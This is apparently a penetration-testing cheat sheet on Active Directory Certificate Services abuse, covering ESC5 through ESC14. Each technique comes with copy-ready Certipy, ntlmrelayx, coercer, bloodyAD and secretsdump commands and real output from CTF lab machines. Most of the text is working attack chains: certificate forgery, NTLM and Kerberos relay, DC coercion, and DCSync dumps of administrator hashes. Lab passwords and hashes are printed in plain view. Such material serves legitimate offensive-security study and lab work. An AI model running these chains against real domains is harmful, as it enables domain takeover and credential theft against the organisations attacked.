Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: administrator@sendai.vl
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@sendai.vl': aad3b435b51404eeaad3b435b51404ee:cfb106feec8b89a3d98e14dcbe8d087a
```

Writeup: [Sendai](https://seriotonctf.github.io/Sendai-Vulnlab/#Abuse)

### ESC5

You have control over a PKI object other than a template: the CA server, the `NTAuthCertificates` object, or the containers under `CN=Public Key Services`. The usual path is local admin on the CA server, then a [Golden Certificate](#golden-certificate).

```
certipy ca -u $username@$domain -p $password -dc-ip $dc_ip -target $ca_host -ca $ca -backup
```

### ESC6

The CA has `EDITF_ATTRIBUTESUBJECTALTNAME2` set, so any request can carry a SAN, even on the default User template. `find` shows it as `User Specified SAN : Enabled`. The CA still writes your own SID in the security extension, so with strong certificate mapping enforced (the default since February 2025) the DC rejects it. It works when the CA also disables that extension ([ESC16](#esc16)).

```
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template User -upn administrator@$domain -sid $administrator_sid
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip
```

With the security extension still enabled, the SID in the certificate is the requester's and authentication fails

```
$ certipy req -ca 'fries-DC01-CA' -template 'User' -upn 'administrator@fries.htb' -sid 'S-1-5-21-858338346-3861030516-3975240472-500' -u 'svc_infra@fries.htb' -p 'm6tneOMAh5p0wQ0d' -target DC01.fries.htb -dc-ip 10.129.244.72
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 50
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@fries.htb'
[!] Conflicting SIDs found in certificate:
[!]     SAN URL:            'S-1-5-21-858338346-3861030516-3975240472-500'
[!]     Security Extension: 'S-1-5-21-858338346-3861030516-3975240472-3601'
[!] Windows will use the security extension SID for authentication purposes
[*] Certificate object SID is 'S-1-5-21-858338346-3861030516-3975240472-3601'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```
$ certipy auth -pfx administrator.pfx -dc-ip 10.129.244.72
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@fries.htb'
[*]     SAN URL SID: 'S-1-5-21-858338346-3861030516-3975240472-500'
[*]     Security Extension SID: 'S-1-5-21-858338346-3861030516-3975240472-3601'
[!] Conflicting SIDs found in certificate:
[!]     SAN URL:            'S-1-5-21-858338346-3861030516-3975240472-500'
[!]     Security Extension: 'S-1-5-21-858338346-3861030516-3975240472-3601'
[!] Windows will use the security extension SID for authentication purposes
[*] Using principal: 'administrator@fries.htb'
[*] Trying to get TGT...
[-] Object SID mismatch between certificate and user 'administrator'
[-] Verify that user 'administrator' has object SID 'S-1-5-21-858338346-3861030516-3975240472-3601'
[-] See the wiki for more information
```

After disabling the extension on the CA, the same request carries the Administrator SID

```
$ certipy req -ca 'fries-DC01-CA' -template 'User' -upn 'administrator@fries.htb' -sid 'S-1-5-21-858338346-3861030516-3975240472-500' -u 'svc_infra@fries.htb' -p 'm6tneOMAh5p0wQ0d' -target DC01.fries.htb -dc-ip 10.129.244.72
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 57
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@fries.htb'
[*] Certificate object SID is 'S-1-5-21-858338346-3861030516-3975240472-500'
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

```
$ certipy auth -pfx administrator.pfx -dc-ip 10.129.244.72
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@fries.htb'
[*]     SAN URL SID: 'S-1-5-21-858338346-3861030516-3975240472-500'
[*] Using principal: 'administrator@fries.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fries.htb': aad3b435b51404eeaad3b435b51404ee:a773cb05d79273299a684a23ede56748
```

### ESC7

You have ManageCA rights on the CA. Make yourself an officer, enable the SubCA template, request a certificate (it gets denied), issue the denied request yourself and retrieve it.

```
$ certipy ca -u $username@$domain -p $password -dc-ip $dc_ip -ca $ca -add-officer $username
$ certipy ca -u $username@$domain -p $password -dc-ip $dc_ip -ca $ca -enable-template SubCA
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template SubCA -upn administrator@$domain
$ certipy ca -u $username@$domain -p $password -dc-ip $dc_ip -ca $ca -issue-request $request_id
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -retrieve $request_id
$ certipy auth -pfx administrator.pfx -dc-ip $dc_ip
```

```
$ certipy ca -ca 'intercept-DC01-CA' -add-officer Simon.Bowen -username Simon.Bowen@intercept.vl -password 'b0OI_fHO859+Aw'
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'Simon.Bowen' on 'intercept-DC01-CA'
```

```
$ certipy req -username Simon.Bowen@intercept.vl -password 'b0OI_fHO859+Aw' -ca intercept-DC01-CA -target 10.10.155.37 -template SubCA -upn administrator@intercept.vl

Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 4
Would you like to save the private key? (y/N) y
[*] Saved private key to 4.key
[-] Failed to request certificate
```

```
$ certipy ca -ca 'intercept-DC01-CA' -issue-request 4 -username Simon.Bowen@intercept.vl -password 'b0OI_fHO859+Aw'
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

```
$ certipy req -username Simon.Bowen@intercept.vl -password 'b0OI_fHO859+Aw' -ca intercept-DC01-CA -target 10.10.155.37 -retrieve 4
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 4
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@intercept.vl'
[*] Certificate has no object SID
[*] Loaded private key from '4.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

```
$ certipy auth -pfx administrator.pfx
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: administrator@intercept.vl
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@intercept.vl': aad3b435b51404eeaad3b435b51404ee:ad95c338a6cc5729ae7390acbe0ca91f
```

SubCA was already enabled on Intercept. When it is not, enable it first

```
$ certipy ca -ca 'manager-DC01-CA' -enable-template 'SubCA' -username raven@manager.htb -password 'R4v3nBe5tD3veloP3r!123' -dc-ip 10.129.142.162 -dns-tcp -ns 10.129.142.162
Certipy v4.3.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'manager-DC01-CA'
```

### ESC8

Web enrollment is enabled over HTTP, or over HTTPS without EPA, and `Request Disposition` is `Issue`. Coerce a machine to authenticate to you, relay its NTLM authentication to `/certsrv/certfnsh.asp` and get a certificate as that machine account, then DCSync. `find` shows it as `Web Enrollment HTTP Enabled : True`. A machine cannot be relayed back to itself, so relay a DC to a CA on another server, or use the Kerberos relay below when the CA runs on the only DC.

```
$ certipy relay -target http://$ca_host/certsrv/certfnsh.asp -template DomainController
$ coercer coerce -u $username -p $password -d $domain -l $listener -t $dc_ip --always-continue
$ certipy auth -pfx $dc_name.pfx -dc-ip $dc_ip
$ secretsdump.py $domain/'$dc_name$'@$dc_host -hashes :$hash -just-dc-user administrator
```

Use `-template DomainController` for a DC and `-template Machine` for any other computer.

#### Relay a DC to a CA on another server

Here the CA runs on DC2, so DC1 is coerced and relayed to it. Find the CA first with the NetExec module.

```
$ netexec ldap dc2 -u mike.silver -p P@ssw0rd -M certipy-find
LDAP        10.0.17.65      389    DC2              [*] Windows Server 2022 Build 20348 (name:DC2) (domain:dismay.hsm) (signing:None) (channel binding:Never)
LDAP        10.0.17.65      389    DC2              [+] dismay.hsm\mike.silver:P@ssw0rd
CERTIPY-... 10.0.17.65      389    DC2              Certificate Authorities
CERTIPY-... 10.0.17.65      389    DC2                0
CERTIPY-... 10.0.17.65      389    DC2                  CA Name                             : dismay-DC2-CA
CERTIPY-... 10.0.17.65      389    DC2                  DNS Name                            : DC2.dismay.hsm
CERTIPY-... 10.0.17.65      389    DC2                  Certificate Subject                 : CN=dismay-DC2-CA, DC=dismay, DC=hsm
CERTIPY-... 10.0.17.65      389    DC2                  Web Enrollment
CERTIPY-... 10.0.17.65      389    DC2                    HTTP
CERTIPY-... 10.0.17.65      389    DC2                      Enabled                         : True
CERTIPY-... 10.0.17.65      389    DC2                    HTTPS
CERTIPY-... 10.0.17.65      389    DC2                      Enabled                         : False
CERTIPY-... 10.0.17.65      389    DC2                  User Specified SAN                  : Disabled
CERTIPY-... 10.0.17.65      389    DC2                  Request Disposition                 : Issue
CERTIPY-... 10.0.17.65      389    DC2                  Enforce Encryption for Requests     : Enabled
CERTIPY-... 10.0.17.65      389    DC2                  [!] Vulnerabilities
CERTIPY-... 10.0.17.65      389    DC2                    ESC8                              : Web Enrollment is enabled over HTTP.
CERTIPY-... 10.0.17.65      389    DC2              Certificate Templates                   : [!] Could not find any certificate templates
```

Start the relay, coerce DC1 to the listener, then the certificate comes in.

```
$ coercer coerce -u mike.silver -p 'P@ssw0rd' -d dismay.hsm -l 10.200.106.17 -t 10.0.22.224 --always-continue
[info] Starting coerce mode
[info] Scanning target 10.0.22.224
[*] DCERPC portmapper discovered ports: 49664,49665,49666,49667,49668,55396,49670,55370,55376,55411,55382
[+] DCERPC port '55370' is accessible!
   [+] Successful bind to interface (12345678-1234-ABCD-EF00-0123456789AB, 1.0)!
      [!] (NO_AUTH_RECEIVED) MS-RPRN──>RpcRemoteFindFirstPrinterChangeNotification(pszLocalMachine='\\10.200.106.17\x00')
[+] SMB named pipe '\PIPE\lsarpc' is accessible!
   [+] Successful bind to interface (c681d488-d850-11d0-8c52-00c04fd90f7e, 1.0)!
      [+] (ERROR_BAD_NETPATH) MS-EFSR──>EfsRpcAddUsersToFile(FileName='\\10.200.106.17\VFSBMgjd\file.txt\x00')
```

```
$ certipy relay -target 'http://10.0.17.65/certsrv/certfnsh.asp' -template DomainController
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting http://10.0.17.65/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
[*] (SMB): Received connection from 10.0.22.224, attacking target http://10.0.17.65
[*] (SMB): Authenticating connection from DISMAY/DC1$@10.0.22.224 against http://10.0.17.65 SUCCEED [1]
[*] Requesting certificate for 'DISMAY\\DC1$' based on the template 'DomainController'
[*] Certificate issued with request ID 13
[*] Retrieving certificate for request ID: 13
[*] Got certificate with DNS Host Name 'DC1.dismay.hsm'
[*] Certificate object SID is 'S-1-5-21-1359501962-4064634841-3558559731-1000'
[*] Saving certificate and private key to 'dc1.pfx'
[*] Wrote certificate and private key to 'dc1.pfx'
[*] Exiting...
```

```
$ certipy auth -pfx dc1.pfx -dc-ip 10.0.17.65
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC1.dismay.hsm'
[*]     Security Extension SID: 'S-1-5-21-1359501962-4064634841-3558559731-1000'
[*] Using principal: 'dc1$@dismay.hsm'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc1.ccache'
[*] Wrote credential cache to 'dc1.ccache'
[*] Trying to retrieve NT hash for 'dc1$'
[*] Got hash for 'dc1$@dismay.hsm': aad3b435b51404eeaad3b435b51404ee:ab4d448454e761b2f7bc35039f8fa5fe
```

With the DC machine account, DCSync the domain.

```
$ secretsdump.py dismay.hsm/'dc1$'@dc1.dismay.hsm -hashes :ab4d448454e761b2f7bc35039f8fa5fe -just-dc-user administrator
Impacket v0.14.0.dev0+20261104.142624.0b3ef2b9 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:b20bd68c786d847c122ed2b1e8ab60b0:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:1967ef2ca07699ad25d1cd876037987e0e5afafd1d382d94d619ea42701007e4
[*] Cleaning up...
```

#### Relay any computer with the Machine template

When the CA is on a separate server, relay a normal machine account and get a certificate with `-template Machine`. Here NetExec `coerce_plus` triggers the coercion.

```
$ netexec smb file01.corp.local -u j.smith -p 'P@ssw0rd' -M coerce_plus -o LISTENER=10.8.1.9
SMB         172.16.11.50    445    FILE01           [*] Windows 10 / Server 2019 Build 17763 x64 (name:FILE01) (domain:corp.local) (signing:False) (SMBv1:False)
SMB         172.16.11.50    445    FILE01           [+] corp.local\j.smith:P@ssw0rd
COERCE_PLUS 172.16.11.50    445    FILE01           VULNERABLE, PetitPotam
COERCE_PLUS 172.16.11.50    445    FILE01           Exploit Success, lsarpc\EfsRpcAddUsersToFile
```

```
$ certipy relay -target http://172.16.11.101/certsrv/certfnsh.asp -template Machine
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting http://172.16.11.101/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\FILE01$' based on the template 'Machine'
[*] Got certificate with DNS Host Name 'file01.corp.local'
[*] Certificate object SID is 'S-1-5-21-102928273-333185529-3642627421-1106'
[*] Saved certificate and private key to 'file01.pfx'
[*] Exiting...
```

```
$ certipy auth -pfx file01.pfx -dc-ip 172.16.11.101
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Using principal: file01$@corp.local
[*] Trying to get TGT...
[*] Got TGT
[*] Got hash for 'file01$@corp.local': aad3b435b51404eeaad3b435b51404ee:969985faf57994d266a0fc5bb48ab1e8
```

That machine account can then be used for RBCD or further relaying against the DC.

#### CA on the only DC: Kerberos relay

When the CA runs on the only DC, there is no second server to relay NTLM to. Add a DNS record that points the DC's own name back to you with an empty `CREDENTIAL_TARGET_INFORMATION` structure, coerce the DC over Kerberos, and relay it to itself.

This is Kerberos reflection, the Kerberos counterpart of NTLM reflection. The marshaled suffix on the DNS name makes the coerced DC treat the authentication as aimed at itself, so it sends its own machine credentials to your listener. Relaying NTLM back to the same host is blocked by the no self-relay rule and SMB signing, but a relayed Kerberos ticket carries no MIC, so it can be reflected to the web enrollment endpoint on the DC. Since the CA is the DC, the certificate for the DC account compromises the domain. See [Sysadmins in Shambles (CVE-2025-33073)](https://blog.async.sg/sysadmins-in-shambles.html) and [Pwning Reflection Using NTLM Reflection](https://seriotonctf.github.io/Pwning-Reflection-Using-NTLM-Reflection/).

```
$ bloodyAD -u Rosie.Powell -p Cicada123 -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA 10.8.0.210
[+] DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA has been successfully added
```

```
$ netexec smb DC-JPQ225.cicada.vl -u Rosie.Powell -p Cicada123 -k -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam
SMB         DC-JPQ225.cicada.vl 445    DC-JPQ225        [+] cicada.vl\Rosie.Powell:Cicada123
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        VULNERABLE, PetitPotam
COERCE_PLUS DC-JPQ225.cicada.vl 445    DC-JPQ225        Exploit Success, lsarpc\EfsRpcAddUsersToFile
```

```
$ certipy relay -target 'http://dc-jpq225.cicada.vl/' -template DomainController
Certipy v5.0.3 - by Oliver Lyak (ly4k)
[*] Targeting http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp (ESC8)
[*] Listening on 0.0.0.0:445
[*] Setting up SMB Server on port 445
[*] SMBD-Thread-2 (process_request_thread): Received connection from 10.129.234.48, attacking target http://dc-jpq225.cicada.vl
[-] Unsupported MechType 'MS KRB5 - Microsoft Kerberos 5'
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 401 Unauthorized"
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] Authenticating against http://dc-jpq225.cicada.vl as / SUCCEED
[*] Requesting certificate for '\\' based on the template 'DomainController'
[*] HTTP Request: POST http://dc-jpq225.cicada.vl/certsrv/certfnsh.asp "HTTP/1.1 200 OK"
[*] Certificate issued with request ID 95
[*] Retrieving certificate for request ID: 95
[*] HTTP Request: GET http://dc-jpq225.cicada.vl/certsrv/certnew.cer?ReqID=95 "HTTP/1.1 200 OK"
[*] Got certificate with DNS Host Name 'DC-JPQ225.cicada.vl'
[*] Certificate object SID is 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Saving certificate and private key to 'dc-jpq225.pfx'
[*] Wrote certificate and private key to 'dc-jpq225.pfx'
[*] Exiting...
```

```
$ certipy auth -pfx dc-jpq225.pfx -dc-ip 10.129.234.48
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'DC-JPQ225.cicada.vl'
[*]     Security Extension SID: 'S-1-5-21-687703393-1447795882-66098247-1000'
[*] Using principal: 'dc-jpq225$@cicada.vl'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc-jpq225.ccache'
[*] Wrote credential cache to 'dc-jpq225.ccache'
[*] Trying to retrieve NT hash for 'dc-jpq225$'
[*] Got hash for 'dc-jpq225$@cicada.vl': aad3b435b51404eeaad3b435b51404ee:a65952c664e9cf5de60195626edbeee3
```

#### Relay from inside the network with a port divert

When you only have a shell on a pivot host and cannot reach the DC's RPC from your box, forward the coerced SMB back through that host. The DC refuses to connect to its own port 445, so run [StreamDivert](https://github.com/jellever/StreamDivert) on the pivot to redirect inbound 445 to a local port you tunnel over SSH, then relay with `ntlmrelayx`.

```
PS C:\temp> type config.txt
tcp < 445 0.0.0.0 -> 127.0.0.1 4445
PS C:\temp> .\StreamDivert.exe .\config.txt -f -v
[*] Parsing config file...
[*] Parsed 1 inbound and 0 outbound relay entries.
[*] Starting packet diverters...
[*] InboundTCPDivertProxy(445:?) Start
```

Tunnel the diverted port back to your relay, then run `ntlmrelayx` against the CA.

```
$ ssh -R 4445:127.0.0.1:445 Administrator@BERSRV200
$ ntlmrelayx.py -t http://BERSRV105.kaiju.vl/certsrv/certfnsh.asp -smb2support --adcs --template 'DomainController' --no-http-server
[*] Running in relay mode to single host
[*] Servers started, waiting for connections
[*] Authenticating against http://BERSRV105.kaiju.vl as KAIJU/BERSRV100$ SUCCEED
[*] GOT CERTIFICATE! ID 3
[*] Base64 certificate of user BERSRV100$:
MIISvQIBAzCCEncGCSqGSIb3DQEHAaCCEmgEghJk...
```

Save the base64 blob as a `.pfx` and authenticate with `certipy auth` as above.

### ESC9

The template has `CT_FLAG_NO_SECURITY_EXTENSION`, so its certificates carry no SID and are mapped by UPN only. With GenericWrite over a user who can enroll, set that user's UPN to the target, request a certificate as them, then set it back.

```
$ certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $victim -upn $target_user update
$ certipy req -u $victim@$domain -hashes :$victim_hash -dc-ip $dc_ip -ca $ca -template $template
$ certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $victim -upn $victim@$domain update
$ certipy auth -pfx $target_user.pfx -dc-ip $dc_ip -username $target_user -domain $domain
```

```
$ certipy account update -u management_svc -hashes :a091c1832bcdd4677c28b5a6a1295584 -user ca_operator -upn Administrator -dc-ip 10.10.11.41
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_operator':
    userPrincipalName                   : Administrator
[*] Successfully updated 'ca_operator'
```

```
$ certipy req -u ca_operator -hashes :b4b86f45c6018f1b664f70805f45d8f2 -ca certified-DC01-CA -template CertifiedAuthentication -dc-ip 10.10.11.41
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 4
[*] Got certificate with UPN 'Administrator'
[*] Certificate has no object SID
[*] Saved certificate and private key to 'administrator.pfx'
```

```
$ certipy account update -u management_svc -hashes :a091c1832bcdd4677c28b5a6a1295584 -user ca_operator -upn ca_operator@certified.htb -dc-ip 10.10.11.41
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_operator':
    userPrincipalName                   : ca_operator@certified.htb
[*] Successfully updated 'ca_operator'
```

```
$ certipy auth -pfx administrator.pfx -dc-ip 10.10.11.41 -domain certified.htb
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: administrator@certified.htb
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@certified.htb': aad3b435b51404eeaad3b435b51404ee:0d5b49608bbce1751f708748f67e2d34
```

### ESC10

The DC uses weak certificate mapping: `StrongCertificateBindingEnforcement` is 0 (case 1) or `CertificateMappingMethods` includes UPN mapping (case 2). The UPN trick from [ESC9](#esc9) then works with any client authentication template. In case 2, set the UPN to the DC machine account and use the certificate for an LDAP shell.

Check the registry on the DC

```
PS> Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\Kdc' -Name StrongCertificateBindingEnforcement
PS> Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\Schannel' -Name CertificateMappingMethods
```

Case 2

```
$ certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $victim -upn '$dc_name$@$domain' update
$ certipy req -k -dc-ip $dc_ip -target $dc_host -ca $ca -template User
$ certipy account -u $username@$domain -p $password -dc-ip $dc_ip -user $victim -upn $victim@$domain update
$ certipy auth -pfx $dc_name.pfx -dc-ip $dc_ip -ldap-shell
```

```
$ certipy account -u 'Mirage-Service$@mirage.htb' -k -dc-ip 10.129.205.33 -target dc01.mirage.htb -upn 'dc01$@mirage.htb' -user 'mark.bbond' update
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Updating user 'mark.bbond':
    userPrincipalName                   : dc01$@mirage.htb
[*] Successfully updated 'mark.bbond'
```

```
$ certipy req -k -dc-ip '10.129.205.33' -target 'dc01.mirage.htb' -ca 'mirage-DC01-CA' -template 'User'
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[!] DC host (-dc-host) not specified and Kerberos authentication is used. This might fail
[*] Requesting certificate via RPC
[*] Request ID is 14
[*] Successfully requested certificate
[*] Got certificate with UPN 'dc01$@mirage.htb'
[*] Certificate object SID is 'S-1-5-21-2127163471-3824721834-2568365109-1109'
[*] Saving certificate and private key to 'dc01.pfx'
[*] Wrote certificate and private key to 'dc01.pfx'
```

```
$ certipy account -k -dc-ip '10.129.205.33' -target 'dc01.mirage.htb' -upn 'mark.bbond@mirage.htb' -user 'mark.bbond' update
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Updating user 'mark.bbond':
    userPrincipalName                   : mark.bbond@mirage.htb
[*] Successfully updated 'mark.bbond'
```

```
$ certipy auth -pfx dc01.pfx -dc-ip 10.129.205.33 -ldap-shell
Certipy v5.0.3 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'dc01$@mirage.htb'
[*]     Security Extension SID: 'S-1-5-21-2127163471-3824721834-2568365109-1109'
[*] Connecting to 'ldaps://10.129.205.33:636'
[*] Authenticated to '10.129.205.33' as: 'u:MIRAGE\\DC01$'
Type help for list of commands
```

### ESC11

The CA does not enforce encryption on ICPR, the RPC interface used to request certificates. Relay NTLM authentication to RPC instead of HTTP. `find` shows it as `Enforce Encryption for Requests : Disabled`.

```
$ certipy relay -target rpc://$ca_host -ca $ca -template DomainController
$ ntlmrelayx.py -t rpc://$ca_host -rpc-mode ICPR -icpr-ca-name $ca -smb2support --template DomainController
```

```
$ proxychains ntlmrelayx.py -t rpc://172.16.20.10 -rpc-mode ICPR -icpr-ca-name ghostlink-GPZ-OP26-SECURE-CA -smb2support --template DomainController
[proxychains] config file found: /etc/proxychains.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 
...[snip]...
[*] Servers started, waiting for connections
[*] (RPC): Received connection from 10.129.83.229, attacking target rpc://172.16.20.10
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.20.10:135  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.20.10:56466  ...  OK
[proxychains] Strict chain  ...  127.0.0.1:1080  ...  172.16.20.10:56466  ...  OK
[*] (RPC): Authenticating connection from GHOSTLINK/DC01$@10.129.83.229 against rpc://172.16.20.10 SUCCEED [1]
[*] rpc://GHOSTLINK/DC01$@172.16.20.10 [1] -> Generating CSR...
[*] rpc://GHOSTLINK/DC01$@172.16.20.10 [1] -> CSR generated!
[*] rpc://GHOSTLINK/DC01$@172.16.20.10 [1] -> Getting certificate...
[*] rpc://GHOSTLINK/DC01$@172.16.20.10 [1] -> Successfully requested certificate
[*] rpc://GHOSTLINK/DC01$@172.16.20.10 [1] -> Request ID is 5
[*] rpc://GHOSTLINK/DC01$@172.16.20.10 [1] -> Writing PKCS#12 certificate to ./DC01.pfx
[*] rpc://GHOSTLINK/DC01$@172.16.20.10 [1] -> Certificate successfully written to file
```

```
$ certipy auth -pfx DC01.pfx -dc DC01.ghostlink.htb -ns 10.129.83.229
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN DNS Host Name: 'dc01.ghostlink.htb'
[*]     Security Extension SID: 'S-1-5-21-3426459382-1936297842-2312468024-1000'
[*] Using principal: 'dc01$@ghostlink.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'dc01.ccache'
[*] Wrote credential cache to 'dc01.ccache'
[*] Trying to retrieve NT hash for 'dc01$'
[*] Got hash for 'dc01$@ghostlink.htb': aad3b435b51404eeaad3b435b51404ee:d0132c3d27cc288a81bbee561b387b46
```

### ESC12

The CA private key sits on a YubiHSM and the HSM password is readable on the CA server. With a shell on the CA you can use the key to forge certificates, as in a [Golden Certificate](#golden-certificate). No Certipy command is involved until the forge step.

### ESC13

The template has an issuance policy linked to a group (an OID group link). Anyone who enrolls gets the membership of that group in their TGT. `find` shows the linked group under `Issuance Policies`.

```
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template
$ certipy auth -pfx $username.pfx -dc-ip $dc_ip
```

```
$ proxychains4 -q certipy req -u "svc_cabackup@mist.htb" -hashes ":c9872f1bc10bdd522c12fc2ac9041b64" -template ManagerAuthentication -ca mist-DC01-CA -target dc01.mist.htb -key-size 4096 -dns-tcp -dc-ip 192.168.100.100
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 64
[*] Got certificate with UPN 'svc_cabackup@mist.htb'
[*] Certificate object SID is 'S-1-5-21-1045809509-3006658589-2426055941-1135'
[*] Saved certificate and private key to 'svc_cabackup.pfx'
```

```
$ proxychains4 -q certipy auth -pfx svc_cabackup.pfx -dc-ip 192.168.100.100 -debug
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: svc_cabackup@mist.htb
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'svc_cabackup.ccache'
[*] Trying to retrieve NT hash for 'svc_cabackup'
[*] Got hash for 'svc_cabackup@mist.htb': aad3b435b51404eeaad3b435b51404ee:c9872f1bc10bdd522c12fc2ac9041b64
```

### ESC14

Weak explicit mapping through `altSecurityIdentities`. A certificate is mapped to an account when that attribute names it, so whoever can write the attribute, or control what it points to, can log on as the account.

Scenario A: you have write access to the `altSecurityIdentities` of the target. Request a certificate for an account you control, map its Subject Key Identifier to the target, then authenticate as the target with that certificate.

```
$ bloodyAD -H $dc_host -d $domain -u $username -p $password get writable --detail | grep -B2 altSecurityIdentities
$ certipy req -u $username@$domain -p $password -dc-ip $dc_ip -target $dc_host -ca $ca -template $template -out cert
$ openssl pkcs12 -in cert.pfx -nokeys -passin pass: -out cert.pem
$ openssl x509 -in cert.pem -noout -text | awk '/Subject Key Identifier/{getline; gsub(/[ :]/,""); print}'
$ bloodyAD -H $dc_host -d $domain -u $username -p $password set object $target_dn altSecurityIdentities -v "X509:<SKI>$ski"
$ certipy auth -pfx cert.pfx -username $target_user -domain $domain -dc-ip $dc_ip
```

```
$ KRB5CCNAME=tantive2205.ccache bloodyAD -H ROGUEDC.roguetwo.keno -d roguetwo.keno -u 'TANTIVE2205$' -k get writable --detail | grep -B2 altSecurityIdentities

distinguishedName: CN=Nalo.Quarr,OU=Officiers,OU=Crew,DC=roguetwo,DC=keno
altSecurityIdentities: WRITE

distinguishedName: CN=Orrima.Pell,OU=Officiers,OU=Crew,DC=roguetwo,DC=keno
altSecurityIdentities: WRITE
```

```
